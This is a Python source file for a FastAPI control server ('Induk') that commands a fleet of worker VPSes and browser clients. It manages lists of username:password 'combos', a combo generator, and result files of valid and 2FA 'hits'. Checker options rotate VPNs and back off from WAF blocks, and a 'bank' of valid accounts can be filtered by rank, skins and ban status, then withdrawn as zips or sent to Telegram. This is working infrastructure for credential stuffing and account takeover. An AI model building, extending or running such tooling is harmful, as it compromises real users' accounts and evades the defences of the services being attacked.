"""FastAPI Induk server: REST API, rate-limited auth, and 2-way WebSocket hub."""

from __future__ import annotations

import asyncio
import base64
import binascii
import contextlib
import hashlib
import hmac
import html
import http.client
import inspect
import io
import ipaddress
import json
import logging
import os
import random
import re
import secrets
import shutil
import string
import subprocess
import tempfile
import time
import urllib.error
import urllib.request
import zipfile
from typing import Literal
from urllib.parse import quote, unquote, urlencode, urlparse
from collections import defaultdict, deque
from concurrent.futures import ThreadPoolExecutor
from contextlib import asynccontextmanager

from fastapi import Depends, FastAPI, File, Form, Header, HTTPException, Query, Request, UploadFile, WebSocket, WebSocketDisconnect
from fastapi.responses import FileResponse, JSONResponse, PlainTextResponse, Response
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel, Field
from starlette.background import BackgroundTask
from starlette.middleware.gzip import GZipMiddleware

from induk.backup import export_induk_bundle, export_induk_bundle_to_file, restore_induk_bundle
from induk.card_parser import (
    AMATEUR_TO_WORLD_BUCKETS,
    CARD_SEP as _CARD_SEP,
    COLLECTOR_BUCKET_SET,
    COLLECTOR_LABEL_MAP,
    COLLECTOR_TIERS as _ALL_COLLECTOR_TIERS,
    RANK_GROUPS,
    extract_upas_from_card,
    merge_bank_records,
    normalize_collector_bucket,
    parse_full_card,
    parse_hit_2fa_line,
    parse_hit_valid_line,
    rc_sort_key as _rc_sort_key,
    split_full_cards as _split_full_cards_helper,
)
from induk.combo_split import (
    _extract_upas_pair,
    assign_per_vps,
    clean_combos,
    extract_done_key_from_line,
    extract_done_keys_from_texts,
    extract_recheck_combos,
    filter_remaining_combos,
    split_combos,
)
from induk.db import IndukDB, _norm_key, effective_telemetry_rate
from induk.gen_service import GenQueueLimitError, GenQueueManager, count_seen_db, generate_combos
from induk.provisioner import (
    UnsupportedOSError,
    provision_gateway_via_ssh,
    provision_via_ssh,
    render_bootstrap_script,
    render_bootstrap_windows,
)
from induk.vpn_pool import build_vpn_tarball, interleave_and_shard, scan_vpn_folders

LOG = logging.getLogger("ufasproxy.induk")


class _RateLimiter:
    """Bounded in-memory sliding-window auth failure limiter (max 10 failures / 60s per IP)."""

    def __init__(
        self, max_fails: int = 10, window_s: float = 60.0, max_ips: int = 2048, *, detail: str = "Too many failed auth attempts"
    ) -> None:
        self.max_fails = max_fails
        self.window_s = window_s
        self.max_ips = max_ips
        self.detail = detail
        self._fails: dict[str, deque[float]] = defaultdict(deque)

    def _prune(self, ip: str, now: float) -> deque[float]:
        q = self._fails[ip]
        cut = now - self.window_s
        while q and q[0] < cut:
            q.popleft()
        return q

    def check(self, ip: str) -> None:
        now = time.monotonic()
        if ip in self._fails and len(self._prune(ip, now)) >= self.max_fails:
            raise HTTPException(
                status_code=429,
                detail=self.detail,
                headers={"Retry-After": str(max(1, int(self.window_s)))},
            )

    def record_fail(self, ip: str) -> None:
        now = time.monotonic()
        if len(self._fails) >= self.max_ips and ip not in self._fails:
            cut = now - self.window_s
            stale = [k for k, q in self._fails.items() if not q or q[-1] < cut]
            for k in stale[: self.max_ips // 2]:
                self._fails.pop(k, None)
            if len(self._fails) >= self.max_ips:
                self._fails.pop(next(iter(self._fails)), None)
        self._prune(ip, now).append(now)

    def reset(self, ip: str) -> None:
        self._fails.pop(ip, None)


class Hub:
    """Manages active 2-way WebSocket connections for worker agents and browser UI clients."""

    def __init__(self) -> None:
        self.agent_sockets: dict[str, WebSocket] = {}
        self.ui_sockets: set[WebSocket] = set()
        self.ui_socket_meta: dict[WebSocket, dict] = {}

    async def push_to_agent(self, vps_id: str, message: dict) -> bool:
        ws = self.agent_sockets.get(vps_id)
        if ws is None:
            return False
        try:
            await asyncio.wait_for(ws.send_json(message), timeout=5.0)
            return True
        except Exception:
            if self.agent_sockets.get(vps_id) is ws:
                self.agent_sockets.pop(vps_id, None)
            return False

    async def broadcast_ui(self, event: dict, *, owner_user: str | None = None, include_owner: bool = False) -> None:
        dead: list[WebSocket] = []
        for ws in list(self.ui_sockets):
            if owner_user is not None:
                meta = self.ui_socket_meta.get(ws) or {}
                ws_user = str(meta.get("username") or "")
                ws_role = str(meta.get("role") or "")
                if ws_user != owner_user and not (include_owner and ws_role == "owner"):
                    continue
            try:
                await asyncio.wait_for(ws.send_json(event), timeout=3.0)
            except Exception:
                dead.append(ws)
        for ws in dead:
            self.ui_sockets.discard(ws)
            self.ui_socket_meta.pop(ws, None)

    async def _close_ws_batch(self, sockets: list[WebSocket], code: int) -> None:
        if not sockets:
            return
        await asyncio.gather(
            *(asyncio.wait_for(ws.close(code=code), timeout=1.5) for ws in sockets),
            return_exceptions=True,
        )

    async def close_user_ui_sockets(self, username: str, code: int = 4001) -> None:
        target = (username or "").strip()
        if not target:
            return
        to_close: list[WebSocket] = []
        for ws in list(self.ui_sockets):
            meta = self.ui_socket_meta.get(ws) or {}
            if meta.get("username") == target:
                self.ui_sockets.discard(ws)
                self.ui_socket_meta.pop(ws, None)
                to_close.append(ws)
        await self._close_ws_batch(to_close, code)

    async def close_agent_sockets(self, vps_ids: list[str] | set[str], code: int = 4001) -> None:
        to_close: list[WebSocket] = []
        for vid in list(vps_ids):
            ws_a = self.agent_sockets.pop(vid, None)
            if ws_a is not None:
                to_close.append(ws_a)
        await self._close_ws_batch(to_close, code)

    async def close_all(self) -> None:
        to_close = list(self.agent_sockets.values()) + list(self.ui_sockets)
        self.agent_sockets.clear()
        self.ui_sockets.clear()
        self.ui_socket_meta.clear()
        await self._close_ws_batch(to_close, 1001)


_VPS_ID_PAT = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}\Z")
_VPS_ID_RE = r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$"
_ALLOWED_COMMANDS = {
    "START", "STOP", "RESTART", "ROTATE_VPN", "SYNC_VPN", "UPDATE_CODE", "BENCHMARK", "SET_INDUK",
    "COLLECT_OUTPUTS", "CLEAR_OUTPUTS", "RESTORE_OUTPUTS", "PUT_FILE", "DELETE_FILE", "RENAME_FILE",
}


def _validate_safe_id(val: str, label: str = "id") -> str:
    s = (val or "").strip()
    if not _VPS_ID_PAT.match(s) or ".." in s:
        raise HTTPException(status_code=422, detail=f"Invalid {label}: {val!r}")
    return s


class RegisterNodeBody(BaseModel):
    vps_id: str = Field(min_length=1, max_length=64, pattern=_VPS_ID_RE)
    name: str = ""
    default_workers: int = Field(default=3, ge=1, le=30)
    os_info: str = ""
    owner_user: str = ""


class BulkCommandBody(BaseModel):
    vps_ids: list[str]
    type: str
    payload: dict = Field(default_factory=dict)


class HitsBatchBody(BaseModel):
    job_id: str
    hit_type: str = "VALID"
    lines: list[str] = Field(default_factory=list)


class RegisterJobBody(BaseModel):
    job_id: str
    filename: str = ""


class LookupValidBody(BaseModel):
    guid: int = Field(ge=1, le=9223372036854775807)
    session: str = Field(min_length=1, max_length=512)
    upas: str = Field(default="", max_length=256)


class AgentLoginAlertBody(BaseModel):
    user: str = Field(default="", max_length=64)
    tty: str = Field(default="", max_length=64)
    rhost: str = Field(default="", max_length=128)
    server_ip: str = Field(default="", max_length=128)
    server_name: str = Field(default="", max_length=128)
    geo: str = Field(default="", max_length=256)
    login_time: str = Field(default="", max_length=64)


class CheckedResultsBody(BaseModel):
    vps_ids: list[str]
    scope: str = "latest"  # "latest" | "all"


class OutputZipBody(BaseModel):
    vps_ids: list[str] = Field(default_factory=list)


class GenRequestBody(BaseModel):
    vps_label: str = Field(default="", max_length=32)
    vps_labels: list[str] | None = Field(default=None, max_length=100)
    count: int = Field(default=1000, ge=1, le=200000)
    countries: list[str] | None = None
    gender: str = "all"


class GenCliTokenCreateBody(BaseModel):
    label: str = Field(min_length=1, max_length=40)
    max_count: int = Field(default=50000, ge=100, le=50000)
    expires_days: float = Field(default=0.0, ge=0.0, le=3650.0)


class GenCliPullBody(BaseModel):
    count: int = Field(default=10000, ge=1, le=50000)
    countries: list[str] | None = Field(default=None, max_length=32)
    gender: str = Field(default="all", max_length=12)


class AutoIdleConfigBody(BaseModel):
    enabled: bool = True
    idle_minutes: int = Field(default=5, ge=1, le=120)
    count: int = Field(default=50000, ge=1000, le=200000)
    default_workers: int = Field(default=3, ge=1, le=30)
    default_tabs: int = Field(default=1, ge=1, le=6)
    default_browsers: int = Field(default=3, ge=0, le=8)
    skip_windows: bool = True


class ClearOutputsBody(BaseModel):
    vps_ids: list[str] = Field(default_factory=list)
    clear_server: bool = True
    stop_running: bool = False
    mode: str = "all"


class RecheckValidBody(BaseModel):
    vps_ids: list[str] = Field(default_factory=list)
    target_vps_ids: list[str] = Field(default_factory=list)
    run_now: bool = False
    save_name: str = ""
    args: list[str] = Field(default_factory=list)
    workers: int | str = "auto"
    two_tab: bool | None = None
    split_strategy: str = "weighted"
    distribute_vpn: bool = False
    vpn_folders: list[str] = Field(default_factory=list)


class OutputRecheckBody(RecheckValidBody):
    folder: str
    filename: str = "hit_valid.txt"


class ServerFileSaveBody(BaseModel):
    filename: str
    content: str
    overwrite: bool = True


class FileRenameBody(BaseModel):
    old_name: str
    new_name: str


class ServerFilePushBody(BaseModel):
    filename: str
    vps_ids: list[str]
    target_name: str = ""
    overwrite: bool = True


class ServerFileRunBody(BaseModel):
    filename: str
    vps_ids: list[str]
    args: list[str] = Field(default_factory=list)
    workers: int | str = "auto"
    two_tab: bool | None = None
    split_strategy: str = "weighted"
    distribute_vpn: bool = False
    vpn_folders: list[str] = Field(default_factory=list)


class VpsFileRenameBody(BaseModel):
    vps_id: str
    src: str
    dst: str


class GatewayReleaseBody(BaseModel):
    lease_id: str = ""
    all: bool = False
    scope: str = "all"


class SwitchGatewayBody(BaseModel):
    gateway_url: str
    gateway_token: str = ""
    verify: bool = True


class RemoveGatewayBody(BaseModel):
    gateway_url: str
    decommission: bool = False


class GatewayProviderExpiryBody(BaseModel):
    provider: str
    expires_at: float | None = None
    days: float | None = Field(default=None, ge=0, le=3650)


class GatewayAuthAddBody(BaseModel):
    provider: str
    username: str
    password: str
    expire_days: float = Field(default=0.0, ge=0.0, le=3650.0)
    ovpn_zip_b64: str = Field(default="", max_length=22_000_000)
    ovpn_files: list[dict] = Field(default_factory=list, max_length=2000)
    gateway_url: str = ""


class GatewayAuthCheckBody(BaseModel):
    force: bool = True
    gateway_url: str = ""


class GatewayAuthRemoveBody(BaseModel):
    name: str
    gateway_url: str = ""


class HybridProxyBody(BaseModel):
    enabled: bool | None = None
    proxies_text: str | None = None
    clear_proxies: bool = False
    max_vpn_slots: int | None = Field(default=None, ge=-1, le=1000)
    per_node_vpn_pct: int | None = Field(default=None, ge=0, le=100)
    quota_limit_gb: float | None = Field(default=None, ge=0.0, le=100000.0)
    plan_limit_mbps: float | None = Field(default=None, ge=0.0, le=100000.0)
    proxy_only_vps: list[str] | None = None
    api_token: str | None = None
    reset_traffic: bool = False
    region_mode: str | None = None
    protocol: str | None = None


class VipProxyBody(BaseModel):
    username: str | None = None
    proxies_text: str | None = None
    clear_proxies: bool = False
    protocol: str = "socks5"
    region_mode: str = "all"


class ProvisionGatewayBody(BaseModel):
    host: str
    port: int = Field(default=22, ge=1, le=65535)
    username: str = "root"
    password: str = ""
    private_key: str = ""
    api_port: int = Field(default=8080, ge=1025, le=65535)
    max_slots: int = Field(default=160, ge=1, le=300)
    gateway_token: str = ""
    auto_switch: bool = True


class BankSyncBackupBody(BaseModel):
    vps_ids: list[str] = Field(default_factory=list)
    timeout_s: float = Field(default=10.0, ge=1.0, le=30.0)


class BankWithdrawBody(BaseModel):
    bank_status: str = "valid"  # "valid" | "2fa"
    collector_buckets: list[str] = Field(default_factory=list)
    rank_groups: list[str] = Field(default_factory=list)
    rank_basis: str = "now"  # "now" | "max"
    min_skins: int = Field(default=0, ge=0, le=5000)
    require_full_info: bool = False
    unbind_only: bool = False
    not_banned_only: bool = False
    search: str = ""
    limit: int = Field(default=0, ge=0, le=50000)
    format: str = "zip"  # "zip" | "telegram"
    dry_run: bool = False


class BankRecheckBody(BaseModel):
    bank_status: str = "valid"  # "valid" | "2fa"
    preset: str = "amateur_to_world"  # "amateur_to_world" | "all" | "custom"
    collector_buckets: list[str] = Field(default_factory=list)
    rank_groups: list[str] = Field(default_factory=list)
    rank_basis: str = "now"
    min_skins: int = Field(default=0, ge=0, le=5000)
    require_full_info: bool = False
    unbind_only: bool = False
    not_banned_only: bool = False
    search: str = ""
    source: str = "bank"  # "bank" | "outputs"
    combo_text: str = ""
    upload_name: str = ""
    vps_ids: list[str] = Field(default_factory=list)
    dry_run: bool = False
    args: list[str] = Field(default_factory=list)
    workers: int | str = "auto"
    two_tab: bool | None = None
    split_strategy: str = "weighted"
    distribute_vpn: bool = False
    vpn_folders: list[str] = Field(default_factory=list)


class ServerFileSplitPushBody(BaseModel):
    filename: str
    vps_ids: list[str]
    split_strategy: str = "weighted"
    target_prefix: str = ""
    overwrite: bool = True
    run_now: bool = False
    args: list[str] = Field(default_factory=list)
    workers: int | str = "auto"
    two_tab: bool | None = None
    distribute_vpn: bool = False
    vpn_folders: list[str] = Field(default_factory=list)


class ServerFilesMergeBody(BaseModel):
    filenames: list[str]
    output_name: str
    mode: str = "merge"  # "merge" | "subtract"
    dedup: bool = True


_COLLECTOR_TIERS = _ALL_COLLECTOR_TIERS[:10]


def _infer_tier_bucket(card: str) -> str:
    b = normalize_collector_bucket(card)
    return "09_collector.txt" if b == "99_basic_valid.txt" else b


class VpnDistributeBody(BaseModel):
    vps_ids: list[str]
    folders: list[str] = Field(default_factory=list)
    sync_now: bool = True


class JobDispatchBody(BaseModel):
    vps_ids: list[str]
    mode: str = "split"  # "split" | "per_vps" | "local"
    split_strategy: str = "weighted"  # "even" | "weighted"
    combo_text: str = ""
    local_combo_path: str = ""
    per_vps_combos: dict[str, str] = Field(default_factory=dict)
    per_vps_filenames: dict[str, str] = Field(default_factory=dict)
    args: list[str] = Field(default_factory=list)
    workers: int | str = "auto"  # "auto" (or 0) | 1..30
    two_tab: bool | None = None
    filename: str = ""
    output_name_override: str = ""
    distribute_vpn: bool = False
    vpn_folders: list[str] = Field(default_factory=list)


class VipBootstrapBody(BaseModel):
    vps_id: str = Field(min_length=1, max_length=64, pattern=_VPS_ID_RE)
    name: str = ""
    default_workers: int = Field(default=3, ge=1, le=30)
    owner_user: str = ""


class ProvisionBody(BaseModel):
    vps_id: str = Field(min_length=1, max_length=64, pattern=_VPS_ID_RE)
    name: str = ""
    mode: str = "ssh"  # "ssh" | "bootstrap"
    host: str = ""
    port: int = Field(default=22, ge=1, le=65535)
    username: str = "root"
    password: str = ""
    private_key: str = ""
    induk_url: str = ""
    repo_url: str = "https://github.com/lilvoda/ufasproxy.git"
    pointer_url: str = ""
    ufasproxy_url: str = ""
    ufasproxy_token: str = ""
    replace_state: bool = False
    auto_resume: bool = True
    owner_user: str = ""
    use_induk_ssh_key: bool = False


class DoCheckBody(BaseModel):
    provider: Literal["digitalocean", "linode"] = "digitalocean"
    token: str = Field(default="", max_length=4096)
    tokens: list[str] = Field(default_factory=list, max_length=10)
    relay_vps_id: str = Field(default="auto", max_length=64)


class DoCreateDropletsBody(BaseModel):
    provider: Literal["digitalocean", "linode"] = "digitalocean"
    token: str = Field(default="", max_length=4096)
    tokens: list[str] = Field(default_factory=list, max_length=10)
    count: int = Field(default=1, ge=1, le=50)
    region: str = "sgp1"
    size: str = "s-4vcpu-8gb-intel"
    image: str = "ubuntu-22-04-x64"
    name_prefix: str = "sgp-4c8g-intel"
    delay_s: int = Field(default=0, ge=0, le=1800)
    relay_vps_id: str = Field(default="auto", max_length=64)
    auto_replace: bool = False
    replace_delay_s: int = Field(default=180, ge=0, le=1800)


class ReplaceVpsBody(BaseModel):
    name: str = ""
    host: str = ""
    port: int = Field(default=22, ge=1, le=65535)
    username: str = "root"
    password: str = ""
    private_key: str = ""
    induk_url: str = ""
    repo_url: str = "https://github.com/lilvoda/ufasproxy.git"
    pointer_url: str = ""
    ufasproxy_url: str = ""
    ufasproxy_token: str = ""
    auto_resume: bool = True
    use_induk_ssh_key: bool = False


_BOOL_CHECKER_FLAGS = {
    "--two-tab",
    "--no-two-tab",
    "--skip-ovpn-test",
    "--retest-ovpn",
    "--no-vpn-ip-check",
    "--no-proxy",
    "--headless",
    "--no-headless",
    "--debug",
    "--ascii",
}
_VAL_CHECKER_FLAGS = {
    "--workers",
    "--tabs",
    "--browsers",
    "--vpn-api-url",
    "--vpn-waf-threshold",
    "--waf-cooldown",
    "--vpn-rotate-every",
}


def _validate_flag_value(flag: str, val: str) -> None:
    if not val or val.startswith("-"):
        raise HTTPException(status_code=400, detail=f"{flag} requires a non-flag value")
    if flag == "--vpn-api-url":
        if not val.startswith(("http://", "https://")):
            raise HTTPException(status_code=400, detail="--vpn-api-url must start with http:// or https://")
    elif flag == "--workers":
        if val != "auto":
            try:
                w = int(val)
                if not (1 <= w <= 30):
                    raise ValueError
            except ValueError as exc:
                raise HTTPException(status_code=400, detail="--workers must be 1..30 or auto") from exc
    elif flag == "--tabs":
        try:
            t_n = int(val)
            if not (0 <= t_n <= 6):
                raise ValueError
        except ValueError as exc:
            raise HTTPException(status_code=400, detail="--tabs must be 0..6") from exc
    elif flag == "--browsers":
        try:
            b_n = int(val)
            if not (0 <= b_n <= 8):
                raise ValueError
        except ValueError as exc:
            raise HTTPException(status_code=400, detail="--browsers must be 0..8") from exc
    elif flag in ("--vpn-waf-threshold", "--vpn-rotate-every"):
        try:
            n = int(val)
            if n < 0 or n > 10000:
                raise ValueError
        except ValueError as exc:
            raise HTTPException(status_code=400, detail=f"{flag} must be a valid integer") from exc
    elif flag == "--waf-cooldown":
        try:
            f = float(val)
            if not (1.0 <= f <= 600.0):
                raise ValueError
        except ValueError as exc:
            raise HTTPException(status_code=400, detail="--waf-cooldown must be 1..600") from exc


def _validate_checker_args(raw_args: list[str]) -> list[str]:
    clean: list[str] = []
    pending_flag = ""
    for tok in raw_args:
        s = str(tok).strip()
        if not s:
            continue
        if pending_flag:
            _validate_flag_value(pending_flag, s)
            clean.append(s)
            pending_flag = ""
            continue
        if not s.startswith("-"):
            raise HTTPException(status_code=400, detail=f"Unexpected positional arg: {s}")
        flag, has_eq, val = s.partition("=")
        if flag in _BOOL_CHECKER_FLAGS:
            if has_eq:
                raise HTTPException(status_code=400, detail=f"{flag} does not take a value")
            clean.append(flag)
        elif flag in _VAL_CHECKER_FLAGS:
            if has_eq:
                _validate_flag_value(flag, val)
                clean.append(s)
            else:
                clean.append(flag)
                pending_flag = flag
        else:
            raise HTTPException(status_code=400, detail=f"Disallowed checker flag: {flag}")
    if pending_flag:
        raise HTTPException(status_code=400, detail=f"{pending_flag} requires a value")
    return clean


def _normalize_checker_sizing_args(
    raw_args: list[str] | None, *, workers: int, tabs: int, browsers: int
) -> tuple[list[str], int, int, int]:
    """Strip stale worker/tab/browser flags and prepend normalized fleet sizing."""
    eff_workers = max(1, min(30, int(workers)))
    eff_tabs = max(1, min(6, int(tabs)))
    eff_browsers = max(0, min(8, int(browsers)))
    filtered_args: list[str] = []
    skip_next = False
    for tok in (str(x) for x in (raw_args or [])):
        if skip_next:
            skip_next = False
            continue
        if tok in ("--workers", "-w", "--tabs", "--browsers"):
            skip_next = True
            continue
        if tok.startswith(("--workers=", "-w=", "--tabs=", "--browsers=")):
            continue
        if tok in ("--two-tab", "--no-two-tab"):
            continue
        filtered_args.append(tok)
    eff_args = ["--tabs", str(eff_tabs), "--two-tab" if eff_tabs >= 2 else "--no-two-tab"]
    if eff_browsers > 0:
        eff_args.extend(["--browsers", str(eff_browsers)])
    eff_args.extend(filtered_args)
    eff_args.extend(["--workers", str(eff_workers)])
    return eff_args, eff_workers, eff_tabs, eff_browsers


class MigrateIndukBody(BaseModel):
    new_induk_url: str = ""
    new_ufasproxy_url: str = ""
    vps_ids: list[str] = Field(default_factory=list)


class LoginBody(BaseModel):
    username: str = Field(default="", max_length=128)
    password: str = Field(default="", max_length=256)
    turnstile_token: str = Field(default="", max_length=4096)


class ChangePasswordBody(BaseModel):
    current_password: str = Field(min_length=1, max_length=256)
    new_password: str = Field(min_length=8, max_length=256)


class CreateUserBody(BaseModel):
    username: str = Field(min_length=2, max_length=32)
    password: str = Field(min_length=8, max_length=256)
    tier: str = Field(default="vip20", max_length=16)
    max_vpn_slots: int | None = Field(default=None, ge=0, le=500)
    max_vps: int | None = Field(default=None, ge=0, le=500)
    expires_days: float = Field(default=0.0, ge=0.0, le=3650.0)
    expires_at: float | None = Field(default=None, ge=0.0)
    telegram_chat_id: str = Field(default="", max_length=64)


class UpdateUserBody(BaseModel):
    password: str | None = Field(default=None, min_length=8, max_length=256)
    tier: str | None = Field(default=None, max_length=16)
    max_vpn_slots: int | None = Field(default=None, ge=0, le=500)
    max_vps: int | None = Field(default=None, ge=0, le=500)
    status: str | None = Field(default=None, max_length=16)
    expires_days: float | None = Field(default=None, ge=0.0, le=3650.0)
    expires_at: float | None = Field(default=None, ge=0.0)
    telegram_chat_id: str | None = Field(default=None, max_length=64)


_UI_SESSION_COOKIE = "ufas_session"
_UI_SESSION_TTL = 43200.0
_UI_CSP = (
    "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; "
    "img-src 'self' data:; connect-src 'self' ws: wss:; frame-ancestors 'none'; "
    "base-uri 'self'; form-action 'self'"
)
_UI_CSP_TURNSTILE = (
    "default-src 'self'; script-src 'self' https://challenges.cloudflare.com; "
    "style-src 'self' 'unsafe-inline'; img-src 'self' data:; "
    "connect-src 'self' ws: wss: https://challenges.cloudflare.com; "
    "frame-src https://challenges.cloudflare.com; child-src https://challenges.cloudflare.com; "
    "frame-ancestors 'none'; "
    "base-uri 'self'; form-action 'self'"
)


def _is_https_request(hdrs, scheme: str, direct_host: str = "") -> bool:
    if (scheme or "").lower() == "https":
        return True
    xfp = (hdrs.get("x-forwarded-proto") or "").split(",")[0].strip().lower()
    return xfp == "https"


def _same_origin_ok(hdrs, direct_host: str = "") -> bool:
    sfs = (hdrs.get("sec-fetch-site") or "").strip().lower()
    if sfs == "cross-site":
        return False
    origin = (hdrs.get("origin") or "").strip()
    if not origin:
        return True
    try:
        o_host = urlparse(origin).netloc.lower()
    except Exception:
        return False
    if direct_host in ("", "127.0.0.1", "::1", "testclient"):
        req_host = (hdrs.get("x-forwarded-host") or hdrs.get("host") or "").split(",")[0].strip().lower()
    else:
        req_host = (hdrs.get("host") or "").split(",")[0].strip().lower()
    return bool(o_host and req_host and o_host == req_host)


def _trusted_forwarded_ip(hdrs, direct_host: str) -> str:
    if direct_host in ("127.0.0.1", "::1"):
        if os.environ.get("INDUK_TRUST_CF_HEADER") == "1":
            cf = (hdrs.get("cf-connecting-ip") or "").strip()
            if cf:
                return cf[:64]
        xff = (hdrs.get("x-forwarded-for") or "").strip()
        if xff:
            parts = [p.strip() for p in xff.split(",") if p.strip()]
            for p in reversed(parts):
                if p not in ("127.0.0.1", "::1"):
                    return p[:64]
            if parts:
                return parts[0][:64]
    return direct_host or "unknown"


class _BodyTooLargeError(Exception):
    pass


def _client_ip(request: Request) -> str:
    direct = request.client.host if request.client else "unknown"
    return _trusted_forwarded_ip(request.headers, direct)


def _ws_client_ip(ws: WebSocket) -> str:
    direct = ws.client.host if ws.client else "unknown"
    return _trusted_forwarded_ip(ws.headers, direct)


def _bearer_token(auth_header: str | None) -> str:
    if not auth_header:
        return ""
    parts = auth_header.split(None, 1)
    if len(parts) == 2 and parts[0].lower() == "bearer":
        return parts[1].strip()
    return ""


_OUTPUT_RESULT_FILES = ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", "err.txt", "full_info_upas_valid.txt")
_OUTPUT_ALLOWED_FILES = _OUTPUT_RESULT_FILES + (".done_valid.txt",)
_SAFE_COLLECTOR_TXT_RE = re.compile(r"^full_info_by_collector/[A-Za-z0-9._-]{1,64}\.txt\Z")


def _is_allowed_output_entry(name: str) -> bool:
    norm = (name or "").replace("\\", "/")
    if norm != name or ".." in norm or norm.startswith("/"):
        return False
    return norm in _OUTPUT_ALLOWED_FILES or bool(_SAFE_COLLECTOR_TXT_RE.match(norm))


def _is_allowed_archive_entry(name: str) -> bool:
    norm = (name or "").replace("\\", "/")
    if norm != name or ".." in norm or norm.startswith("/") or "/" not in norm:
        return False
    folder, rest = norm.split("/", 1)
    return bool(_VPS_ID_PAT.match(folder)) and _is_allowed_output_entry(rest)


_MAX_ZIP_UPLOAD_BYTES = 100 * 1024 * 1024
_MAX_ZIP_ENTRY_BYTES = 50 * 1024 * 1024
_MAX_ZIP_TOTAL_UNCOMPRESSED = 250 * 1024 * 1024


def _validate_and_read_output_zip(raw: bytes, entry_checker=_is_allowed_output_entry) -> dict[str, str]:
    if len(raw) > _MAX_ZIP_UPLOAD_BYTES:
        raise ValueError(f"Output zip too large (>{_MAX_ZIP_UPLOAD_BYTES} bytes)")
    parsed: dict[str, str] = {}
    total_uncompressed = 0
    with zipfile.ZipFile(io.BytesIO(raw), "r") as zf:
        for info in zf.infolist():
            if ((info.external_attr >> 16) & 0o170000) == 0o120000:
                raise ValueError(f"Symlink entry not allowed: {info.filename}")
            if not entry_checker(info.filename):
                raise ValueError(f"Disallowed entry in output zip: {info.filename}")
            if info.file_size > _MAX_ZIP_ENTRY_BYTES:
                raise ValueError(f"Zip entry too large: {info.filename}")
            total_uncompressed += info.file_size
            if total_uncompressed > _MAX_ZIP_TOTAL_UNCOMPRESSED:
                raise ValueError("Zip uncompressed payload too large")
        total_read = 0
        for info in zf.infolist():
            chunks: list[bytes] = []
            read_so_far = 0
            with zf.open(info, "r") as zmember:
                while True:
                    blk = zmember.read(65536)
                    if not blk:
                        break
                    read_so_far += len(blk)
                    total_read += len(blk)
                    if read_so_far > _MAX_ZIP_ENTRY_BYTES or total_read > _MAX_ZIP_TOTAL_UNCOMPRESSED:
                        raise ValueError(f"Zip bomb detected in {info.filename}")
                    chunks.append(blk)
            parsed[info.filename] = b"".join(chunks).decode("utf-8", errors="ignore")
    return parsed


def _send_telegram_zip_sync(
    tg_token: str, tg_chat_id: str, filename: str, zip_bytes: bytes, caption: str
) -> dict:
    boundary = f"----ufpBoundary{secrets.token_hex(8)}"
    parts: list[bytes] = []
    for k, v in (("chat_id", tg_chat_id), ("caption", caption)):
        parts.append(
            f"--{boundary}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n".encode("utf-8")
        )
    parts.append(
        (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="document"; filename="{filename}"\r\n'
            f"Content-Type: application/zip\r\n\r\n"
        ).encode("utf-8")
        + zip_bytes
        + b"\r\n"
    )
    parts.append(f"--{boundary}--\r\n".encode("utf-8"))
    body = b"".join(parts)
    req = urllib.request.Request(
        f"https://api.telegram.org/bot{tg_token}/sendDocument",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=25.0) as resp:
        import json as _json

        return _json.loads(resp.read().decode("utf-8", "replace"))


def create_app(
    db_path: str | None = None,
    api_key: str | None = None,
    data_dir: str | None = None,
    repo_dir: str | None = None,
    username: str | None = None,
    password: str | None = None,
    tg_token: str | None = None,
    tg_chat_id: str | None = None,
    turnstile_site_key: str | None = None,
    turnstile_secret_key: str | None = None,
    state_backup_interval_s: float = 300.0,
    auto_idle_poll_s: float = 15.0,
) -> FastAPI:
    base_data = os.path.abspath(data_dir or os.environ.get("INDUK_DATA_DIR", "induk_data"))
    ts_site = (turnstile_site_key if turnstile_site_key is not None else os.environ.get("TURNSTILE_SITE_KEY", "")).strip()
    ts_secret = (turnstile_secret_key if turnstile_secret_key is not None else os.environ.get("TURNSTILE_SECRET_KEY", "")).strip()
    ts_enabled = bool(ts_site and ts_secret)
    if bool(ts_site) != bool(ts_secret):
        LOG.warning("Partial Turnstile configuration detected; both TURNSTILE_SITE_KEY and TURNSTILE_SECRET_KEY are required. Staying disabled.")
    resolved_db = db_path or os.environ.get("INDUK_DB_PATH") or os.path.join(base_data, "induk.db")
    resolved_repo = os.path.abspath(repo_dir or os.environ.get("INDUK_REPO_DIR", os.getcwd()))
    resolved_user = (username if username is not None else (os.environ.get("INDUK_USER") or "lilvoda")).strip() or "lilvoda"
    resolved_pass = password if password is not None else os.environ.get("INDUK_PASS", "")
    resolved_key = api_key if api_key is not None else os.environ.get("INDUK_API_KEY", "")
    resolved_tg_tok = (
        tg_token
        if tg_token is not None
        else (os.environ.get("INDUK_TG_TOKEN") or os.environ.get("UFASPROXY_TG_TOKEN") or "")
    ).strip()
    resolved_tg_chat = (
        tg_chat_id
        if tg_chat_id is not None
        else (os.environ.get("INDUK_TG_CHAT_ID") or os.environ.get("UFASPROXY_TG_CHAT_ID") or "")
    ).strip()
    _env_ptr = os.environ.get("INDUK_POINTER_URL")
    default_pointer_url = (
        ""
        if (_env_ptr is not None and _env_ptr.strip().lower() in ("off", "none"))
        else (_env_ptr.strip() if _env_ptr is not None else "https://raw.githubusercontent.com/lilvoda/ufasproxy/pointer/pointer.json")
    )
    resolved_public_url = (os.environ.get("INDUK_PUBLIC_URL") or "").strip().rstrip("/")
    offline_s = float(os.environ.get("INDUK_OFFLINE_S", "45.0"))
    stall_s = float(os.environ.get("INDUK_STALL_S", "180.0"))

    db = IndukDB(resolved_db)
    hub = Hub()
    limiter = _RateLimiter()
    user_limiter = _RateLimiter()
    agent_limiter = _RateLimiter()
    gen_cli_limiter = _RateLimiter()
    gen_pull_limiter = _RateLimiter(max_fails=20, window_s=60.0, detail="Too many failed gen DB pull requests")
    gen_pull_req_limiter = _RateLimiter(max_fails=120, window_s=60.0, detail="Too many gen DB pull requests")
    login_alert_limiter = _RateLimiter(max_fails=10, window_s=60.0, detail="Too many login alerts")
    http_limiter = _RateLimiter(max_fails=300, window_s=60.0, max_ips=4096, detail="Too many requests")
